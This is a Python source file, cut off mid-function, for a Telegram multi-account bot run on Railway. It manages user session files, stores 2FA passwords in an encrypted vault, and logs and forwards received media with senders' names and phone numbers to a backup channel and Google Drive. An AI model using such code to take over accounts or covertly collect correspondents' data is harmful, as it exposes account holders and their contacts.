# -*- coding: utf-8 -*-
"""
Telegram Master V14.5-fixed18 — Railway edition
Telethon user-account core + aiogram remote control (+ optional Google Drive backup).

Railway notes:
  * Railway's container filesystem is ephemeral. Attach a Volume to the service;
    its mount path (RAILWAY_VOLUME_MOUNT_PATH) is used as the data directory, so
    sessions, config, 2FA vault and history.db survive redeploys and restarts.
  * All secrets come from Railway service Variables (no Colab Secrets / Drive mount).
  * Google Drive (service account) is OPTIONAL and only used as an extra backup.
  * SIGTERM (sent by Railway on redeploy/stop) is handled: the bot shuts down
    gracefully and flushes state before the container exits.
  * Run exactly ONE replica: the same Telegram session must never be used from
    two places at once (AuthKeyDuplicated).
"""

import os
import json
import asyncio
import time
import shutil
import logging
import logging.handlers
import re
import sqlite3
import tempfile
import io
from pathlib import Path
from datetime import datetime, timezone
from typing import Dict, List, Optional, Any, Tuple
from contextlib import contextmanager

import aiohttp
from cryptography.fernet import Fernet, InvalidToken
from telethon import TelegramClient, events
try:
    from telethon_secret_chat import SecretChatManager
except ImportError:
    SecretChatManager = None
from telethon.errors import (
    FloodWaitError,
    SessionPasswordNeededError,
    AuthKeyError,
    RPCError,
    PasswordHashInvalidError,
)

# ============================================================
# 0) PATHS
# ============================================================

# Priority: explicit TELEGRAM_DATA_DIR > Railway Volume mount path > /data
_volume = os.getenv("RAILWAY_VOLUME_MOUNT_PATH") or "/data"
BASE_DIR = Path(os.getenv("TELEGRAM_DATA_DIR") or (Path(_volume) / "TelegramMaster"))

SYSTEM_DIR = BASE_DIR / "00_SYSTEM"
SESSIONS_DIR = BASE_DIR / "01_SESSIONS"
MEDIA_DIR = BASE_DIR / "02_MEDIA"
MEDIA_TEMP_DIR = MEDIA_DIR / "TEMP"
MEDIA_SAVED_DIR = MEDIA_DIR / "SAVED"
BACKUPS_DIR = BASE_DIR / "03_BACKUPS"
SESSION_BACKUPS_DIR = BACKUPS_DIR / "SESSIONS"
MEDIA_BACKUPS_DIR = BACKUPS_DIR / "MEDIA"
LOG_DIR = BASE_DIR / "04_LOGS"
RUNTIME_DIR = BASE_DIR / "05_RUNTIME"
AUTH_TEMP_DIR = RUNTIME_DIR / "AUTH_TEMP"

CONFIG_FILE = SYSTEM_DIR / "config.json"
ACCOUNTS_FILE = SYSTEM_DIR / "accounts.json"
SETTINGS_FILE = SYSTEM_DIR / "settings.json"
HISTORY_DB = SYSTEM_DIR / "history.db"
MANIFEST_FILE = SYSTEM_DIR / "README.txt"
LOG_FILE = LOG_DIR / "bot.log"
VAULT_FILE = SYSTEM_DIR / "secure_vault.enc"

for folder in (
    BASE_DIR, SYSTEM_DIR, SESSIONS_DIR, MEDIA_DIR, MEDIA_TEMP_DIR,
    MEDIA_SAVED_DIR, BACKUPS_DIR, SESSION_BACKUPS_DIR, MEDIA_BACKUPS_DIR,
    LOG_DIR, RUNTIME_DIR, AUTH_TEMP_DIR,
):
    folder.mkdir(parents=True, exist_ok=True)

if not MANIFEST_FILE.exists():
    MANIFEST_FILE.write_text(
        "Telegram Master V14.2.1\n\n"
        "00_SYSTEM  = local configuration and account state\n"
        "01_SESSIONS = Telegram .session files\n"
        "02_MEDIA   = temporary and saved media\n"
        "03_BACKUPS = optional local backup copies\n"
        "04_LOGS    = rotating application logs\n"
        "05_RUNTIME = runtime-only application data\n"
        "AUTH_TEMP  = temporary login sessions removed unless auth succeeds\n\n"
        "Secrets are supplied only through environment variables.\n",
        encoding="utf-8",
    )

TEMP_DOWNLOAD_DIR = MEDIA_TEMP_DIR


# ============================================================
# 0.5) GOOGLE DRIVE PERSISTENCE
# ============================================================

class GoogleDriveSync:
    """Drive-backed persistence using a service-account-accessible folder."""
    SCOPES = ["https://www.googleapis.com/auth/drive"]
    FOLDER_MIME = "application/vnd.google-apps.folder"

    def __init__(self, root: Path):
        self.root = root
        self.folder_id = os.getenv("GOOGLE_DRIVE_FOLDER_ID", "").strip()
        self.credentials_json = os.getenv("GOOGLE_SERVICE_ACCOUNT_JSON", "").strip()
        self.credentials_b64 = os.getenv("GOOGLE_SERVICE_ACCOUNT_JSON_B64", "").strip()
        self.service = None
        self.enabled = False
        self._initialized = False
        self._dirty = True

    @property
    def configured(self) -> bool:
        return bool(self.folder_id and (self.credentials_json or self.credentials_b64))

    def mark_dirty(self, _path: Optional[Path] = None):
        self._dirty = True

    def _init_service(self) -> bool:
        if self._initialized:
            return self.enabled
        self._initialized = True
        if not self.folder_id:
            logger.warning("Google Drive disabled: GOOGLE_DRIVE_FOLDER_ID missing.")
            return False
        raw = self.credentials_json
        if not raw and self.credentials_b64:
            try:
                import base64
                raw = base64.b64decode(self.credentials_b64).decode("utf-8")
            except Exception:
                logger.exception("Could not decode GOOGLE_SERVICE_ACCOUNT_JSON_B64.")
                return False
        if not raw:
            logger.warning("Google Drive disabled: service-account credentials missing.")
            return False
        try:
            from google.oauth2.service_account import Credentials
            from googleapiclient.discovery import build
            info = json.loads(raw)
            creds = Credentials.from_service_account_info(info, scopes=self.SCOPES)
            self.service = build("drive", "v3", credentials=creds, cache_discovery=False)
            self.enabled = True
            logger.info("Google Drive persistence initialized.")
            return True
        except Exception:
            logger.exception("Google Drive initialization failed.")
            self.enabled = False
            return False

    @staticmethod
    def _escape(value: str) -> str:
        return value.replace("\\", "\\\\").replace("'", "\\'")

    def _find_child(self, parent_id: str, name: str, mime_type: Optional[str] = None):
        if not self._init_service():
            return None
        q = [f"'{parent_id}' in parents", "trashed = false", f"name = '{self._escape(name)}'"]
        if mime_type:
            q.append(f"mimeType = '{mime_type}'")
        result = self.service.files().list(q=" and ".join(q), fields="files(id,name,mimeType,modifiedTime)", pageSize=100).execute()
        rows = result.get("files", [])
        return rows[0] if rows else None

    def _ensure_folder(self, parent_id: str, name: str) -> str:
        existing = self._find_child(parent_id, name, self.FOLDER_MIME)
        if existing:
            return existing["id"]
        created = self.service.files().create(
            body={"name": name, "mimeType": self.FOLDER_MIME, "parents": [parent_id]},
            fields="id",
        ).execute()
        return created["id"]

    def _remote_parent(self, rel_parent: Path) -> str:
        parent = self.folder_id
        for part in rel_parent.parts:
            if part in ("", "."):
                continue
            parent = self._ensure_folder(parent, part)
        return parent

    def pull(self) -> bool:
        if not self._init_service():
            return False
        try:
            self._pull_folder(self.folder_id, Path("."))
            self._dirty = False
            logger.info("Google Drive sync-down completed.")
            return True
        except Exception:
            logger.exception("Google Drive sync-down failed.")
            return False

    def _pull_folder(self, parent_id: str, rel_dir: Path):
        from googleapiclient.http import MediaIoBaseDownload
        token = None
        while True:
            response = self.service.files().list(
                q=f"'{parent_id}' in parents and trashed = false",
                fields="nextPageToken,files(id,name,mimeType,modifiedTime)",
                pageSize=1000,
                pageToken=token,
            ).execute()
            for item in response.get("files", []):
                rel = rel_dir / item["name"]
                local = self.root / rel
                if item.get("mimeType") == self.FOLDER_MIME:
                    local.mkdir(parents=True, exist_ok=True)
                    self._pull_folder(item["id"], rel)
                    continue
                download = not local.exists()
                if local.exists():
                    try:
                        lm = datetime.fromtimestamp(local.stat().st_mtime, tz=timezone.utc)
                        rm = datetime.fromisoformat(item["modifiedTime"].replace("Z", "+00:00"))
                        download = rm > lm
                    except Exception:
                        download = False
                if download:
                    local.parent.mkdir(parents=True, exist_ok=True)
                    request = self.service.files().get_media(fileId=item["id"])
                    with local.open("wb") as fh:
                        downloader = MediaIoBaseDownload(fh, request, chunksize=8 * 1024 * 1024)
                        done = False
                        while not done:
                            _, done = downloader.next_chunk()
            token = response.get("nextPageToken")
            if not token:
                break

    def sync_up(self, force: bool = False) -> bool:
        if not force and not self._dirty:
            return True
        if not self._init_service():
            return False
        try:
            from googleapiclient.http import MediaFileUpload
            excluded = ("02_MEDIA/TEMP", "05_RUNTIME/AUTH_TEMP")
            for path in self.root.rglob("*"):
                if not path.is_file():
                    continue
                rel = path.relative_to(self.root).as_posix()
                if any(rel == x or rel.startswith(x + "/") for x in excluded):
                    continue
                parent = self._remote_parent(path.relative_to(self.root).parent)
                existing = self._find_child(parent, path.name)
                media = MediaFileUpload(str(path), resumable=True)
                if existing:
                    self.service.files().update(fileId=existing["id"], media_body=media).execute()
                else:
                    self.service.files().create(body={"name": path.name, "parents": [parent]}, media_body=media, fields="id").execute()
            self._dirty = False
            logger.info("Google Drive sync-up completed.")
            return True
        except Exception:
            logger.exception("Google Drive sync-up failed.")
            return False

drive_sync = GoogleDriveSync(BASE_DIR)


def print_data_layout():
    """Show the data directory layout once at startup."""
    print(f"\n📁 Data directory: {BASE_DIR}")
    print("├── 00_SYSTEM/    config, accounts, settings, history, vault")
    print("├── 01_SESSIONS/  Telegram session files")
    print("├── 02_MEDIA/     temporary and saved media")
    print("├── 03_BACKUPS/   optional local backups")
    print("├── 04_LOGS/      rotating logs")
    print("└── 05_RUNTIME/   runtime-only files")
    print()


# ============================================================
# 1) LOGGING
# ============================================================

logger = logging.getLogger("TelegramMasterV14_5_fixed18")
logger.setLevel(logging.INFO)
logger.propagate = False

if not logger.handlers:
    formatter = logging.Formatter(
        "%(asctime)s - %(name)s - %(levelname)s - %(message)s"
    )

    file_handler = logging.handlers.RotatingFileHandler(
        LOG_FILE,
        maxBytes=5 * 1024 * 1024,
        backupCount=5,
        encoding="utf-8",
    )
    file_handler.setFormatter(formatter)

    stream_handler = logging.StreamHandler()
    stream_handler.setFormatter(formatter)

    logger.addHandler(file_handler)
    logger.addHandler(stream_handler)

# ============================================================
# 2) RUNTIME SETTINGS
# ============================================================

MAX_CONCURRENT_CLIENTS = 5
MAX_INFO_CONCURRENT = 3

MAX_RETRY = 3
RETRY_DELAY = 5
HTTP_TIMEOUT = 120

REMOTE_STATE_TIMEOUT = 10 * 60
CACHE_TTL = 60

BOT_TOKEN: Optional[str] = None
REMOTE_BOT_TOKEN: Optional[str] = None
REMOTE_ADMIN_IDS: set[int] = set()
BACKUP_CHANNEL_INPUT: Optional[str] = None
API_ID: Optional[int] = None
API_HASH: Optional[str] = None
VAULT_KEY: Optional[bytes] = None

_bot_session: Optional[aiohttp.ClientSession] = None

# ============================================================
# 3) SAFE CONFIG FILE
# ============================================================

class ConfigManager:
    @staticmethod
    def load(file_path: Path, default: Optional[dict] = None) -> dict:
        if default is None:
            default = {}

        if not file_path.exists():
            return dict(default)

        try:
            with file_path.open("r", encoding="utf-8") as f:
                data = json.load(f)
            return data if isinstance(data, dict) else dict(default)

        except json.JSONDecodeError as e:
            logger.error("JSON decode error in %s: %s", file_path, e)
            backup_path = file_path.with_suffix(file_path.suffix + ".corrupted_backup")
            try:
                shutil.copy2(file_path, backup_path)
            except OSError as backup_error:
                logger.warning("Could not preserve corrupted config: %s", backup_error)
            return dict(default)

        except OSError as e:
            logger.error("Error loading %s: %s", file_path, e)
            return dict(default)

    @staticmethod
    def save(file_path: Path, data: dict) -> bool:
        try:
            file_path.parent.mkdir(parents=True, exist_ok=True)

            fd, temp_name = tempfile.mkstemp(
                prefix=f".{file_path.name}.",
                suffix=".tmp",
                dir=str(file_path.parent),
            )

            try:
                with os.fdopen(fd, "w", encoding="utf-8") as f:
                    json.dump(
                        data,
                        f,
                        indent=4,
                        ensure_ascii=False,
                    )
                    f.flush()
                    os.fsync(f.fileno())

                os.replace(temp_name, file_path)

            finally:
                if os.path.exists(temp_name):
                    try:
                        os.remove(temp_name)
                    except OSError:
                        pass

            drive_sync.mark_dirty(file_path)
            return True

        except OSError as e:
            logger.error("Error saving %s: %s", file_path, e)
            return False


# ============================================================
# 4) SQLITE HISTORY
# ============================================================

class HistoryStore:
    def __init__(self, db_path: Path):
        self.db_path = db_path
        self._initialize()

    def _connect(self):
        conn = sqlite3.connect(str(self.db_path), timeout=30)
        conn.row_factory = sqlite3.Row
        return conn

    def _initialize(self):
        with self._connect() as conn:
            conn.execute(
                """
                CREATE TABLE IF NOT EXISTS history (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    timestamp TEXT NOT NULL,
                    sender_name TEXT,
                    sender_username TEXT,
                    phone TEXT,
                    file_name TEXT,
                    file_size_bytes INTEGER,
                    media_type TEXT,
                    caption_snippet TEXT
                )
                """
            )
            conn.execute(
                "CREATE INDEX IF NOT EXISTS idx_history_timestamp "
                "ON history(timestamp)"
            )
            conn.commit()

    def add(self, entry: dict):
        with self._connect() as conn:
            conn.execute(
                """
                INSERT INTO history (
                    timestamp,
                    sender_name,
                    sender_username,
                    phone,
                    file_name,
                    file_size_bytes,
                    media_type,
                    caption_snippet
                )
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                (
                    entry.get("timestamp"),
                    entry.get("sender_name"),
                    entry.get("sender_username"),
                    entry.get("phone"),
                    entry.get("file_name"),
                    entry.get("file_size_bytes", 0),
                    entry.get("media_type"),
                    entry.get("caption_snippet"),
                ),
            )
            conn.commit()
            drive_sync.mark_dirty(self.db_path)

    def last(self, limit: int = 10) -> List[dict]:
        with self._connect() as conn:
            rows = conn.execute(
                """
                SELECT timestamp, sender_name, sender_username, phone,
                       file_name, file_size_bytes, media_type, caption_snippet
                FROM history
                ORDER BY id DESC
                LIMIT ?
                """,
                (limit,),
            ).fetchall()

        return [dict(row) for row in rows]

history_store = HistoryStore(HISTORY_DB)

# ============================================================
# 5) SETTINGS MANAGER
# ============================================================

class SettingsManager:
    def __init__(self):
        self._active_status: Dict[str, bool] = {}
        self._load()

    def _load(self):
        data = ConfigManager.load(SETTINGS_FILE, {"accounts": {}})
        self._active_status = {}

        for name, info in data.get("accounts", {}).items():
            self._active_status[name] = bool(info.get("active", True))

    def save(self):
        data = {
            "accounts": {
                name: {"active": active}
                for name, active in self._active_status.items()
            }
        }
        ConfigManager.save(SETTINGS_FILE, data)

    def get(self, session_name: str, default: bool = True) -> bool:
        return self._active_status.get(session_name, default)

    def set(self, session_name: str, active: bool):
        self._active_status[session_name] = bool(active)
        self.save()

    def toggle(self, session_name: str) -> bool:
        new_status = not self.get(session_name)
        self.set(session_name, new_status)
        return new_status

    def remove(self, session_name: str):
        if session_name in self._active_status:
            del self._active_status[session_name]
            self.save()

    def sync_with_sessions(self):
        session_names = get_session_files()
        changed = False

        for name in session_names:
            if name not in self._active_status:
                self._active_status[name] = True
                changed = True

        stale = [n for n in self._active_status if n not in session_names]
        for name in stale:
            del self._active_status[name]
            changed = True

        if changed:
            self.save()

        return dict(self._active_status)

settings_manager = SettingsManager()

# ============================================================
# 6) TELEGRAM CLIENT MANAGER
# ============================================================

class ClientManager:
    def __init__(self):
        self.clients: Dict[str, TelegramClient] = {}
        self.tasks: Dict[str, asyncio.Task] = {}
        self.lock = asyncio.Lock()

    def get(self, name: str) -> Optional[TelegramClient]:
        return self.clients.get(name)

    def names(self) -> List[str]:
        return list(self.clients.keys())

    async def add_running_client(
        self,
        name: str,
        client: TelegramClient,
    ):
        async with self.lock:
            self.clients[name] = client

            task = asyncio.create_task(
                self._run_client(name, client),
                name=f"telegram-client-{name}",
            )
            self.tasks[name] = task

    async def _run_client(self, name: str, client: TelegramClient):
        try:
            await client.run_until_disconnected()
        except asyncio.CancelledError:
            raise
        except Exception:
            logger.exception("Client task crashed for %s", name)
        finally:
            async with self.lock:
                current = self.clients.get(name)
                if current is client:
                    self.clients.pop(name, None)

                task = self.tasks.get(name)
                current_task = asyncio.current_task()
                if task is current_task:
                    self.tasks.pop(name, None)

    async def remove(self, name: str):
        async with self.lock:
            client = self.clients.pop(name, None)
            task = self.tasks.pop(name, None)

        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)

        if client:
            try:
                await client.disconnect()
            except Exception as e:
                logger.warning("Disconnect error for %s: %s", name, e)

    async def stop_all(self):
        names = self.names()
        if names:
            await asyncio.gather(
                *(self.remove(name) for name in names),
                return_exceptions=True,
            )

client_manager = ClientManager()

# ============================================================
# 7) REMOTE STATE
# ============================================================

remote_state: Dict[int, dict] = {}
remote_state_lock = asyncio.Lock()

async def clear_remote_state(chat_id: int):
    async with remote_state_lock:
        state = remote_state.pop(chat_id, None)

    if not state:
        return

    client = state.get("client")
    if client:
        try:
            await client.disconnect()
        except Exception:
            pass

    if state.get("temp_session"):
        session_name = state.get("session_name")
        if session_name:
            delete_temp_session_files(session_name)

async def cleanup_expired_remote_states():
    now = time.monotonic()
    expired = []

    async with remote_state_lock:
        for chat_id, state in remote_state.items():
            if now - state.get("last_activity", now) > REMOTE_STATE_TIMEOUT:
                expired.append(chat_id)

    for chat_id in expired:
        await clear_remote_state(chat_id)
        logger.info("Expired remote state for chat_id=%s", chat_id)

    purge_stale_auth_temp_sessions()

# ============================================================
# 8) DEVICE DATA
# ============================================================

DEVICE_MODEL = os.getenv("TELEGRAM_DEVICE_MODEL", "TelegramMaster Railway")  # unchanged default; override via env if desired
SYSTEM_VERSION = os.getenv("TELEGRAM_SYSTEM_VERSION", "Linux")

def get_device_model(_filename_hash: str) -> Tuple[str, str]:
    return DEVICE_MODEL, SYSTEM_VERSION


def generate_session_filename(phone: str) -> str:
    return f"{int(time.time())}_{phone}"

# ============================================================
# 9) SESSION FILE HELPERS
# ============================================================

def get_session_files() -> List[str]:
    if not SESSIONS_DIR.exists():
        return []

    return sorted(
        p.stem
        for p in SESSIONS_DIR.iterdir()
        if p.is_file() and p.name.endswith(".session")
    )


def delete_session_files(session_name: str):
    for ext in (".session", ".session-journal"):
        path = SESSIONS_DIR / f"{session_name}{ext}"
        try:
            if path.exists():
                path.unlink()
                logger.info("Deleted session file: %s", path)
        except OSError as e:
            logger.warning("Could not delete %s: %s", path, e)


def delete_temp_session_files(session_name: str):
    for ext in (".session", ".session-journal"):
        path = AUTH_TEMP_DIR / f"{session_name}{ext}"
        try:
            if path.exists():
                path.unlink()
                logger.info("Deleted temporary auth session: %s", path)
        except OSError as e:
            logger.warning("Could not delete temporary session %s: %s", path, e)


def promote_authenticated_session(session_name: str) -> bool:
    temp_files = [
        AUTH_TEMP_DIR / f"{session_name}.session",
        AUTH_TEMP_DIR / f"{session_name}.session-journal",
    ]
    existing = [p for p in temp_files if p.exists()]

    if not (AUTH_TEMP_DIR / f"{session_name}.session").exists():
        logger.error("Temporary authenticated session is missing: %s", session_name)
        return False

    final_session = SESSIONS_DIR / f"{session_name}.session"
    final_journal = SESSIONS_DIR / f"{session_name}.session-journal"

    try:
        if final_session.exists():
            logger.error("Refusing to overwrite existing session: %s", final_session)
            delete_temp_session_files(session_name)
            return False

        tmp_final = SESSIONS_DIR / f".{session_name}.promote.tmp"
        shutil.copy2(AUTH_TEMP_DIR / f"{session_name}.session", tmp_final)
        os.replace(tmp_final, final_session)

        temp_journal = AUTH_TEMP_DIR / f"{session_name}.session-journal"
        if temp_journal.exists():
            tmp_journal = SESSIONS_DIR / f".{session_name}.journal.promote.tmp"
            shutil.copy2(temp_journal, tmp_journal)
            os.replace(tmp_journal, final_journal)

        for path in existing:
            try:
                path.unlink()
            except OSError:
                pass

        drive_sync.mark_dirty(final_session)
        logger.info("Authenticated session promoted to 01_SESSIONS: %s", session_name)
        return True

    except Exception:
        logger.exception("Failed to promote authenticated session: %s", session_name)
        for leftover in (
            SESSIONS_DIR / f".{session_name}.promote.tmp",
            SESSIONS_DIR / f".{session_name}.journal.promote.tmp",
        ):
            try:
                if leftover.exists():
                    leftover.unlink()
            except OSError:
                pass
        delete_session_files(session_name)
        return False


def purge_stale_auth_temp_sessions(max_age_seconds: int = REMOTE_STATE_TIMEOUT):
    now = time.time()
    for path in AUTH_TEMP_DIR.glob("*.session"):
        try:
            if now - path.stat().st_mtime > max_age_seconds:
                delete_temp_session_files(path.stem)
        except OSError:
            pass

# ============================================================
# 10) ACCOUNTS STORAGE
# ============================================================

def load_accounts() -> dict:
    data = ConfigManager.load(ACCOUNTS_FILE, {})
    changed = False
    for _name, info in data.items():
        if not isinstance(info, dict):
            continue
        if "two_fa" in info:
            info.pop("two_fa", None)
            info["two_fa_enabled"] = True
            changed = True
        elif "two_fa_enabled" not in info:
            info["two_fa_enabled"] = False
            changed = True
    if changed:
        ConfigManager.save(ACCOUNTS_FILE, data)
    return data

def save_accounts(accounts: dict) -> bool:
    return ConfigManager.save(ACCOUNTS_FILE, accounts)

def normalize_phone(value: str) -> str:
    return re.sub(r"\D", "", value or "")

def find_account_by_phone(phone: str) -> Optional[Tuple[str, dict]]:
    target = normalize_phone(phone)
    if not target:
        return None
    for session_name, info in load_accounts().items():
        if info.get("logged_out"):
            continue
        if normalize_phone(str(info.get("phone", ""))) == target:
            return session_name, info
    return None

def upsert_account(session_name: str, data: dict):
    accounts = load_accounts()
    accounts[session_name] = data
    save_accounts(accounts)

def remove_account(session_name: str):
    accounts = load_accounts()
    if session_name in accounts:
        del accounts[session_name]
        save_accounts(accounts)

# ============================================================
# 11) SECRETS / ENVIRONMENT
# ============================================================

def load_runtime_secrets():
    global BOT_TOKEN, REMOTE_BOT_TOKEN, REMOTE_ADMIN_IDS, BACKUP_CHANNEL_INPUT, API_ID, API_HASH

    api_id_raw = os.getenv("TELEGRAM_API_ID", "").strip()
    api_hash = os.getenv("TELEGRAM_API_HASH", "").strip()
    bot_token = os.getenv("TELEGRAM_BOT_TOKEN", "").strip()
    remote_token = os.getenv("TELEGRAM_REMOTE_BOT_TOKEN", "").strip()
    admin_ids_raw = os.getenv("TELEGRAM_REMOTE_ADMIN_IDS", "").strip()
    backup_channel_raw = os.getenv("TELEGRAM_BACKUP_CHANNEL", "").strip()
    vault_key_raw = os.getenv("TELEGRAM_2FA_VAULT_KEY", "").strip()

    if not api_id_raw or not api_hash or not bot_token or not remote_token:
        raise RuntimeError("Missing required Telegram environment variables.")

    try:
        API_ID = int(api_id_raw)
    except (TypeError, ValueError):
        raise ValueError("TELEGRAM_API_ID is invalid.")

    API_HASH = api_hash
    BOT_TOKEN = bot_token
    REMOTE_BOT_TOKEN = remote_token
    BACKUP_CHANNEL_INPUT = backup_channel_raw or None

    global VAULT_KEY
    if vault_key_raw:
        try:
            candidate_key = vault_key_raw.encode("ascii")
            Fernet(candidate_key)
            VAULT_KEY = candidate_key
            logger.info("2FA vault key loaded.")
        except Exception as exc:
            raise ValueError("TELEGRAM_2FA_VAULT_KEY is invalid. Generate a Fernet key.") from exc
    else:
        VAULT_KEY = None
        logger.warning("2FA vault key not configured; 2FA passwords will not be stored.")

    REMOTE_ADMIN_IDS = set()
    for raw in admin_ids_raw.split(","):
        raw = raw.strip()
        if raw:
            try:
                REMOTE_ADMIN_IDS.add(int(raw))
            except ValueError:
                logger.warning("Ignoring invalid admin ID environment value.")
    if not REMOTE_ADMIN_IDS:
        raise RuntimeError("TELEGRAM_REMOTE_ADMIN_IDS must contain at least one numeric Telegram user ID.")

    drive_sync.folder_id = os.getenv("GOOGLE_DRIVE_FOLDER_ID", "").strip()
    drive_sync.credentials_json = os.getenv("GOOGLE_SERVICE_ACCOUNT_JSON", "").strip()
    drive_sync.credentials_b64 = os.getenv("GOOGLE_SERVICE_ACCOUNT_JSON_B64", "").strip()
    if drive_sync.configured:
        logger.info("Google Drive backup is enabled.")
    else:
        logger.info("Google Drive backup is disabled; using the Railway Volume only.")
    logger.info("Runtime configuration loaded from environment variables.")


# ============================================================
# 12) HTTP SESSION / BOT API
# ============================================================

async def get_bot_session() -> aiohttp.ClientSession:
    global _bot_session

    if _bot_session is None or _bot_session.closed:
        timeout = aiohttp.ClientTimeout(total=HTTP_TIMEOUT)
        _bot_session = aiohttp.ClientSession(timeout=timeout)

    return _bot_session

async def close_bot_session():
    global _bot_session

    if _bot_session and not _bot_session.closed:
        await _bot_session.close()

    _bot_session = None

async def validate_channel_via_bot(channel_input: str) -> bool:
    if not BOT_TOKEN:
        return False

    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/getChat"
        session = await get_bot_session()

        async with session.post(
            url,
            json={"chat_id": channel_input},
        ) as resp:
            if resp.status == 200:
                return True

            text = await resp.text()
            logger.warning("Bot getChat failed: HTTP %s - %s", resp.status, text[:300])
            return False

    except Exception as e:
        logger.warning("validate_channel_via_bot error: %s", e)
        return False

async def send_via_bot(
    file_path: str,
    caption: str,
    chat_id: Any,
    retry: int = 2,
) -> bool:
    if not BOT_TOKEN:
        return False

    for attempt in range(1, retry + 1):
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
            session = await get_bot_session()

            data = aiohttp.FormData()
            data.add_field("chat_id", str(chat_id))
            data.add_field("caption", caption)

            with open(file_path, "rb") as f:
                data.add_field(
                    "document",
                    f,
                    filename=os.path.basename(file_path),
                )

                async with session.post(url, data=data) as resp:
                    if resp.status == 200:
                        logger.info("File sent via Bot API successfully.")
                        return True

                    response_text = await resp.text()
                    logger.error(
                        "Bot API error HTTP %s: %s",
                        resp.status,
                        response_text[:500],
                    )

                    if resp.status in (400, 403):
                        return False

        except asyncio.TimeoutError:
            logger.warning("Bot upload timeout on attempt %s", attempt)

        except OSError as e:
            logger.error("Could not read upload file: %s", e)
            return False

        except Exception:
            logger.exception("Bot upload error on attempt %s", attempt)

        if attempt < retry:
            delay = RETRY_DELAY * (2 ** (attempt - 1))
            await asyncio.sleep(min(delay, 30))

    return False

# ============================================================
# 13) BACKUP CHANNEL
# ============================================================

backup_channel_entity = None
backup_channel_input_cached = None

def get_configured_backup_channel() -> Optional[str]:
    if BACKUP_CHANNEL_INPUT:
        return str(BACKUP_CHANNEL_INPUT).strip() or None

    config = ConfigManager.load(CONFIG_FILE)
    value = config.get("backup_channel")
    if value is None:
        return None
    value = str(value).strip()
    return value or None

async def get_backup_channel(
    client: TelegramClient,
) -> Optional[Any]:
    global backup_channel_entity
    global backup_channel_input_cached

    channel_input = get_configured_backup_channel()

    if not channel_input:
        return None

    channel_input = str(channel_input).strip()

    if (
        backup_channel_entity is not None
        and backup_channel_input_cached == channel_input
    ):
        return backup_channel_entity

    try:
        if channel_input.lstrip("-").isdigit():
            entity = await client.get_entity(int(channel_input))
        else:
            entity = await client.get_entity(channel_input)

        # fresh_backup_entity_patched: force-refresh from Telegram API to avoid stale forum=False cache
        try:
            from telethon.tl import types as _tl_types, functions as _tl_functions
            if hasattr(entity, "access_hash") and getattr(entity, "access_hash", None) is not None:
                _inp = _tl_types.InputChannel(entity.id, entity.access_hash)
            else:
                _inp = await client.get_input_entity(entity)
            _fresh = await client(_tl_functions.channels.GetChannelsRequest([_inp]))
            if getattr(_fresh, "chats", None):
                entity = _fresh.chats[0]
                logger.info(
                    "Backup destination refreshed: id=%s title=%r forum=%s megagroup=%s broadcast=%s",
                    getattr(entity, "id", None),
                    getattr(entity, "title", None),
                    getattr(entity, "forum", None),
                    getattr(entity, "megagroup", None),
                    getattr(entity, "broadcast", None),
                )
        except Exception as _ref_exc:
            logger.warning("Could not refresh backup destination (%s: %s); using cached entity.", type(_ref_exc).__name__, _ref_exc)

        backup_channel_entity = entity
        backup_channel_input_cached = channel_input

        return entity

    except Exception as e:
        logger.warning("Could not resolve backup channel: %s", e)
        return None

async def send_to_backup_channel(
    client: TelegramClient,
    file_path: str,
    caption: str,
    retry: int = MAX_RETRY,
) -> bool:
    if not os.path.exists(file_path):
        logger.error("Backup file not found: %s", file_path)
        return False

    channel_input = get_configured_backup_channel()

    if not channel_input:
        logger.warning("Backup channel is not configured.")
        return False

    channel_input = str(channel_input).strip()

    try:
        chat_id = (
            int(channel_input)
            if channel_input.lstrip("-").isdigit()
            else channel_input
        )
    except (TypeError, ValueError):
        chat_id = channel_input

    entity = await get_backup_channel(client)

    if entity is not None:
        for attempt in range(1, retry + 1):
            try:
                await client.send_file(
                    entity,
                    file_path,
                    caption=caption,
                    force_document=False,
                )
                logger.info(
                    "Backup sent through user client: attempt %s",
                    attempt,
                )
                return True

            except FloodWaitError as e:
                logger.warning(
                    "FloodWait while backing up: %s seconds",
                    e.seconds,
                )
                await asyncio.sleep(e.seconds)

            except Exception as e:
                logger.warning(
                    "Backup attempt %s failed: %s",
                    attempt,
                    e,
                )

                error_text = str(e)
                access_error = any(
                    marker in error_text
                    for marker in (
                        "Invalid channel object",
                        "CHAT_ADMIN_REQUIRED",
                        "USER_NOT_PARTICIPANT",
                        "Could not find the input entity",
                    )
                )

                if access_error:
                    if await send_via_bot(
                        file_path,
                        caption,
                        chat_id,
                    ):
                        return True

            if attempt < retry:
                await asyncio.sleep(
                    min(RETRY_DELAY * (2 ** (attempt - 1)), 60)
                )

    return await send_via_bot(
        file_path,
        caption,
        chat_id,
        retry=MAX_RETRY,
    )


# ============================================================
# 15.7) BOT API TOPIC BACKUP (bot_topic_backup_patched)
import html as _html_std
html = _html_std
try:
    import aiohttp as _aiohttp_std
    aiohttp = _aiohttp_std
except Exception:
    aiohttp = None
# staging_all_files_patched

# safe_media_delete_patched
def _safe_delete_media(path) -> bool:
    """Only delete files inside 02_MEDIA/TEMP or 02_MEDIA/SAVED. Never 01_SESSIONS or 00_SYSTEM."""
    if not path:
        return False
    try:
        p = Path(path).resolve()
        media_root = MEDIA_DIR.resolve()
        sessions_root = SESSIONS_DIR.resolve()
        system_root = SYSTEM_DIR.resolve()
        temp_root = MEDIA_TEMP_DIR.resolve()
        saved_root = MEDIA_SAVED_DIR.resolve()
    except Exception:
        return False

    for protected in (sessions_root, system_root):
        try:
            p.relative_to(protected)
            logger.warning("Refusing to delete protected path: %s", p)
            return False
        except ValueError:
            pass

    allowed = False
    for sub in (temp_root, saved_root):
        try:
            p.relative_to(sub)
            allowed = True
            break
        except ValueError:
            pass

    if not allowed:
        logger.warning("Refusing to delete outside media temp/saved dirs: %s", p)
        return False

    if p.exists() and p.is_file():
        try:
            p.unlink()
            logger.info("Media temp file deleted: %s", p)
            return True
        except OSError as exc:
            logger.warning("Could not delete media file %s: %s", p, exc)
    return False


def _cleanup_media_temp_startup() -> int:
    removed = 0
    try:
        if MEDIA_TEMP_DIR.exists():
            for item in MEDIA_TEMP_DIR.iterdir():
